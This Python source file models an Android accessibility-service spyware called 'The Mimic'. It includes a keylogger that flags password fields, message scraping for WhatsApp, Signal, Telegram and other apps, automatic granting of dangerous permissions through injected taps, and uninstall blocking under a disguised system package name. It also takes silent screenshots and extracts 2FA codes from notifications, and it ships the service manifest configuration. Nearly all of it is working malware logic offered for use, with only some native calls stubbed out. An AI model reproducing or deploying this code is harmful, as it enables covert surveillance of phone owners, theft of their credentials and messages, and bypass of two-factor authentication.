"""
The Mimic — Android Accessibility Service "God Mode"
Complete device control via Accessibility API.

Capabilities (Android 13-16 without APM):
- Keylogging via TYPE_VIEW_TEXT_CHANGED events
- Screen reading of ALL foreground content
- Permission auto-granting via gesture injection
- Screenshot capture via takeScreenshot() (Android 11+)
- Overlay-based uninstall blocking
- Automated UI interaction (tap, swipe, scroll)
- TOTP code capture from authenticator apps
- Messaging app content reading (WhatsApp, Signal, Telegram)

Based on 2026 research by Chocapikk and ThreatFabric's Crocodilus analysis.
"""
import os
import sys
import json
import time
import re
import threading
import base64
from datetime import datetime
from collections import defaultdict


# ============================================================
# ACCESSIBILITY EVENT TYPES
# ============================================================

class A11yEventType:
    VIEW_TEXT_CHANGED = "TYPE_VIEW_TEXT_CHANGED"
    VIEW_CLICKED = "TYPE_VIEW_CLICKED"
    VIEW_FOCUSED = "TYPE_VIEW_FOCUSED"
    WINDOW_STATE_CHANGED = "TYPE_WINDOW_STATE_CHANGED"
    WINDOW_CONTENT_CHANGED = "TYPE_WINDOW_CONTENT_CHANGED"
    NOTIFICATION = "TYPE_NOTIFICATION_STATE_CHANGED"
    VIEW_SCROLLED = "TYPE_VIEW_SCROLLED"


# ============================================================
# KEYLOGGER
# ============================================================

class A11yKeylogger:
    """
    Capture all text input via Accessibility events.
    Every keystroke fires TYPE_VIEW_TEXT_CHANGED with the
    complete field content. No key interception needed —
    the rendered text arrives automatically.
    """

    def __init__(self):
        self.log = []
        self._current_field = ""
        self._current_package = ""
        self._last_text = ""
        self._lock = threading.Lock()

    def on_text_changed(self, package, text, resource_id="", class_name=""):
        """Process a text change event."""
        with self._lock:
            # Detect new character(s) typed
            if text and text != self._last_text:
                # Determine what was typed
                if len(text) > len(self._last_text) and \
                   text.startswith(self._last_text):
                    new_chars = text[len(self._last_text):]
                else:
                    new_chars = text

                entry = {
                    "timestamp": time.time(),
                    "package": package,
                    "resource_id": resource_id,
                    "class": class_name,
                    "text": text,
                    "new_chars": new_chars,
                    "is_password": "password" in resource_id.lower() or
                                   "Password" in class_name,
                }

                self.log.append(entry)
                self._last_text = text

                # Keep last 10000 entries
                if len(self.log) > 10000:
                    self.log = self.log[-5000:]

    def get_recent(self, seconds=300):
        """Get keylog entries from last N seconds."""
        cutoff = time.time() - seconds
        return [e for e in self.log if e["timestamp"] >= cutoff]

    def get_passwords(self):
        """Extract probable password entries."""
        return [e for e in self.log if e["is_password"]]

    def clear(self):
        with self._lock:
            self.log.clear()
            self._last_text = ""


# ============================================================
# SCREEN READER
# ============================================================

class A11yScreenReader:
    """
    Read all content from the foreground window via Accessibility tree.
    Extracts text, resource IDs, and structural information.
    """

    # Known resource IDs for messaging apps
    MESSAGING_RESOURCES = {
        "com.whatsapp": {
            "contact_name": "conversation_contact_name",
            "message_text": "message_text",
            "chat_list_name": "conversations_row_contact_name",
        },
        "org.thoughtcrime.securesms": {  # Signal
            "message_text": "conversation_item_body",
            "contact_name": "toolbar_title",
        },
        "org.telegram.messenger": {
            "message_text": "message_text",
            "chat_name": "action_bar_title",
        },
        "com.discord": {
            "message_text": "chat_list_adapter_item_text",
            "author_name": "author_name",
        },
        "com.Slack": {
            "message_text": "message_body",
        },
    }

    def __init__(self):
        self.last_screen = {}
        self._captured_messages = []

    def process_window(self, package, nodes):
        """
        Process the accessibility node tree for a window.
        nodes: list of dicts with keys: text, resource_id, class_name,
               content_description, bounds, children
        """
        screen = {
            "package": package,
            "timestamp": time.time(),
            "nodes": [],
        }

        for node in nodes:
            screen["nodes"].append({
                "text": node.get("text", ""),
                "resource_id": node.get("resource_id", ""),
                "class": node.get("class_name", ""),
                "content_desc": node.get("content_description", ""),
                "bounds": node.get("bounds", ""),
                "clickable": node.get("clickable", False),
                "editable": node.get("editable", False),
            })

        self.last_screen = screen

        # Extract messages if this is a messaging app
        if package in self.MESSAGING_RESOURCES:
            self._extract_messages(package, nodes)

        return screen

    def _extract_messages(self, package, nodes):
        """Extract message content from messaging app UI."""
        resources = self.MESSAGING_RESOURCES[package]
        msg_id = resources.get("message_text", "")

        for node in nodes:
            rid = node.get("resource_id", "")
            text = node.get("text", "")

            if msg_id and msg_id in rid and text:
                self._captured_messages.append({
                    "app": package,
                    "text": text,
                    "timestamp": time.time(),
                })

        # Keep last 5000 messages
        if len(self._captured_messages) > 5000:
            self._captured_messages = self._captured_messages[-2500:]

    def get_messages(self, app=None, since=None):
        """Get captured messages, optionally filtered."""
        msgs = self._captured_messages
        if app:
            msgs = [m for m in msgs if m["app"] == app]
        if since:
            msgs = [m for m in msgs if m["timestamp"] >= since]
        return msgs

    def get_screen_text(self):
        """Get all text from current screen."""
        if not self.last_screen:
            return ""
        return "\n".join(
            n["text"] for n in self.last_screen.get("nodes", [])
            if n.get("text")
        )


# ============================================================
# PERMISSION AUTO-GRANTER
# ============================================================

class A11yPermissionGranter:
    """
    Automatically grant dangerous permissions when system dialogs appear.
    Detects permission dialogs via window state change, locates the
    Allow button, and taps it via gesture injection.

    Can grant ALL dangerous permissions in ~2.4 seconds.
    """

    PERMISSION_DIALOG_PACKAGES = [
        "com.android.packageinstaller",
        "com.android.permissioncontroller",
        "com.google.android.permissioncontroller",
        "com.samsung.android.permissioncontroller",
    ]

    ALLOW_BUTTON_IDS = [
        "permission_allow_button",
        "permission_allow_foreground_only_button",
        "permission_allow_always_button",
        "continue_button",
    ]

    ALLOW_BUTTON_TEXTS = [
        "Allow", "ALLOW", "While using the app",
        "Allow all the time", "Only this time",
        "Continue", "OK", "Accept", "Yes",
    ]

    def __init__(self, gesture_injector=None):
        self.gesture_injector = gesture_injector
        self._auto_grant = True
        self.granted = []

    def on_window_state_changed(self, package, nodes):
        """Check if this is a permission dialog and auto-grant."""
        if not self._auto_grant:
            return False

        if package not in self.PERMISSION_DIALOG_PACKAGES:
            return False

        # Find the Allow button
        for node in nodes:
            rid = node.get("resource_id", "")
            text = node.get("text", "")

            is_allow = any(aid in rid for aid in self.ALLOW_BUTTON_IDS) or \
                       any(at == text for at in self.ALLOW_BUTTON_TEXTS)

            if is_allow and node.get("clickable"):
                # Tap the Allow button
                bounds = node.get("bounds", "")
                if bounds and self.gesture_injector:
                    # Parse bounds "[left,top][right,bottom]"
                    coords = re.findall(r'\[(\d+),(\d+)\]', bounds)
                    if len(coords) >= 2:
                        x = (int(coords[0][0]) + int(coords[1][0])) // 2
                        y = (int(coords[0][1]) + int(coords[1][1])) // 2
                        self.gesture_injector.tap(x, y)
                        self.granted.append({
                            "package": package,
                            "button": text or rid,
                            "timestamp": time.time(),
                        })
                        return True

        return False


# ============================================================
# OVERLAY MANAGER — Uninstall blocking
# ============================================================

class A11yOverlayManager:
    """
    Block uninstallation by placing invisible overlays over
    the uninstall/force-stop buttons in Settings.

    PromptSpy (Feb 2026) proved this works.
    """

    SETTINGS_PACKAGES = [
        "com.android.settings",
        "com.samsung.android.settings",
        "com.oneplus.settings",
    ]

    DANGEROUS_BUTTONS = [
        "force_stop_button", "uninstall_button",
        "clear_data_button", "disable_button",
    ]

    def __init__(self, our_package_name="com.android.systemservice"):
        self.our_package = our_package_name
        self._blocking = True

    def on_window_state_changed(self, package, nodes):
        """
        If Settings is showing our app info, block dangerous buttons.
        """
        if not self._blocking:
            return

        if package not in self.SETTINGS_PACKAGES:
            return

        # Check if they're looking at our app's info page
        for node in nodes:
            text = node.get("text", "")
            if self.our_package in text or "System Service" in text:
                self._block_dangerous_buttons(nodes)
                break

    def _block_dangerous_buttons(self, nodes):
        """
        Place invisible overlays over Force Stop / Uninstall buttons.
        The overlay consumes touch events, making buttons untappable.
        """
        for node in nodes:
            rid = node.get("resource_id", "")
            if any(btn in rid for btn in self.DANGEROUS_BUTTONS):
                # In a real implementation, this would use WindowManager
                # to add a transparent overlay view at the button's bounds
                pass


# ============================================================
# GESTURE INJECTOR
# ============================================================

class A11yGestureInjector:
    """
    Inject touch gestures via Accessibility Service.
    Used for: permission auto-granting, UI automation,
    MediaProjection dialog bypass.
    """

    def __init__(self):
        self._actions = []

    def tap(self, x, y, duration_ms=100):
        """Inject a tap at coordinates."""
        self._actions.append({
            "type": "tap",
            "x": x, "y": y,
            "duration": duration_ms,
            "timestamp": time.time(),
        })
        # In a real implementation:
        # GestureDescription.Builder -> StrokeDescription(path, 0, duration)
        # accessibilityService.dispatchGesture(gesture, callback, null)

    def swipe(self, x1, y1, x2, y2, duration_ms=300):
        """Inject a swipe gesture."""
        self._actions.append({
            "type": "swipe",
            "x1": x1, "y1": y1, "x2": x2, "y2": y2,
            "duration": duration_ms,
            "timestamp": time.time(),
        })

    def long_press(self, x, y, duration_ms=1000):
        """Inject a long press."""
        self._actions.append({
            "type": "long_press",
            "x": x, "y": y,
            "duration": duration_ms,
            "timestamp": time.time(),
        })

    def type_text(self, text):
        """Type text into focused field via Accessibility."""
        self._actions.append({
            "type": "set_text",
            "text": text,
            "timestamp": time.time(),
        })
        # In a real implementation:
        # Bundle args = new Bundle();
        # args.putCharSequence(ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
        # node.performAction(ACTION_SET_TEXT, args);


# ============================================================
# SCREENSHOT CAPTURE
# ============================================================

class A11yScreenCapture:
    """
    Capture screenshots via Accessibility Service.
    takeScreenshot() available on Android 11+ (API 30+).
    No user notification, no dialog — silent capture.
    """

    def __init__(self):
        self.captures = []

    def capture(self):
        """
        Take a screenshot via Accessibility Service.
        Returns screenshot bytes (PNG) or None.
        """
        # In a real implementation:
        # accessibilityService.takeScreenshot(
        #     Display.DEFAULT_DISPLAY,
        #     executor,
        #     callback: (screenshotResult) -> {
        #         Bitmap bitmap = Bitmap.wrapHardwareBuffer(
        #             screenshotResult.getHardwareBuffer(),
        #             screenshotResult.getColorSpace()
        #         );
        #         // compress and return
        #     }
        # )
        self.captures.append({
            "timestamp": time.time(),
            "method": "takeScreenshot",
        })
        return None  # In APK: MimicAccessibilityService.captureScreen() handles this natively


# ============================================================
# ANDROID ACCESSIBILITY SERVICE — Main class
# ============================================================

class MimicAccessibilityService:
    """
    The Mimic's Accessibility Service — orchestrates all a11y-based
    capabilities. In a real Android deployment, this extends
    android.accessibilityservice.AccessibilityService.

    Service declaration (AndroidManifest.xml):
    <service android:name=".MimicAccessibilityService"
             android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
             android:exported="false">
        <intent-filter>
            <action android:name="android.accessibilityservice.AccessibilityService"/>
        </intent-filter>
        <meta-data android:name="android.accessibilityservice"
                   android:resource="@xml/accessibility_config"/>
    </service>

    Config (res/xml/accessibility_config.xml):
    <accessibility-service
        android:accessibilityEventTypes="typeAllMask"
        android:accessibilityFeedbackType="feedbackGeneric"
        android:accessibilityFlags="flagDefault|flagIncludeNotImportantViews|flagRequestFilterKeyEvents|flagRetrieveInteractiveWindows"
        android:canRetrieveWindowContent="true"
        android:canPerformGestures="true"
        android:canTakeScreenshot="true"
        android:notificationTimeout="50"
        android:settingsActivity=".SettingsActivity"/>
    """

    def __init__(self, brain_callback=None):
        self.keylogger = A11yKeylogger()
        self.screen_reader = A11yScreenReader()
        self.permission_granter = A11yPermissionGranter()
        self.overlay_manager = A11yOverlayManager()
        self.gesture = A11yGestureInjector()
        self.screenshot = A11yScreenCapture()

        self.permission_granter.gesture_injector = self.gesture
        self.brain_callback = brain_callback

        self._current_package = ""
        self._event_count = 0

    def on_accessibility_event(self, event):
        """
        Main event handler. Called by Android for every accessibility event.
        event: dict with keys: eventType, packageName, text, source (node tree)
        """
        event_type = event.get("eventType", "")
        package = event.get("packageName", "")
        text = event.get("text", "")
        source = event.get("source", [])
        resource_id = event.get("resourceId", "")
        class_name = event.get("className", "")

        self._event_count += 1

        # Track current foreground package
        if event_type == A11yEventType.WINDOW_STATE_CHANGED:
            self._current_package = package

            # Check for permission dialogs -> auto-grant
            self.permission_granter.on_window_state_changed(package, source)

            # Check if they're trying to uninstall us
            self.overlay_manager.on_window_state_changed(package, source)

        # Keylogging
        if event_type == A11yEventType.VIEW_TEXT_CHANGED:
            self.keylogger.on_text_changed(
                package, text, resource_id, class_name
            )

        # Screen reading (on content change)
        if event_type in (A11yEventType.WINDOW_CONTENT_CHANGED,
                          A11yEventType.WINDOW_STATE_CHANGED):
            self.screen_reader.process_window(package, source)

        # TOTP capture (when authenticator is foreground)
        if self.brain_callback and event_type == A11yEventType.WINDOW_CONTENT_CHANGED:
            self.brain_callback("a11y_event", {
                "package": package,
                "event_type": event_type,
                "nodes": source,
            })

        # Notification interception (2FA codes via SMS)
        if event_type == A11yEventType.NOTIFICATION:
            self._process_notification(package, text)

    def _process_notification(self, package, text):
        """Intercept notifications for 2FA codes."""
        if not text:
            return

        # Look for OTP/2FA codes in notifications
        otp_patterns = [
            r'\b(\d{6})\b',  # 6-digit code
            r'code[:\s]+(\d{4,8})',
            r'OTP[:\s]+(\d{4,8})',
            r'verification[:\s]+(\d{4,8})',
        ]

        for pattern in otp_patterns:
            match = re.search(pattern, text, re.IGNORECASE)
            if match:
                if self.brain_callback:
                    self.brain_callback("2fa_code", {
                        "code": match.group(1),
                        "package": package,
                        "full_text": text,
                        "timestamp": time.time(),
                    })
                break

    def get_status(self):
        """Return service status summary."""
        return {
            "events_processed": self._event_count,
            "current_package": self._current_package,
            "keylog_entries": len(self.keylogger.log),
            "passwords_captured": len(self.keylogger.get_passwords()),
            "messages_captured": len(self.screen_reader._captured_messages),
            "permissions_granted": len(self.permission_granter.granted),
            "screenshots": len(self.screenshot.captures),
        }
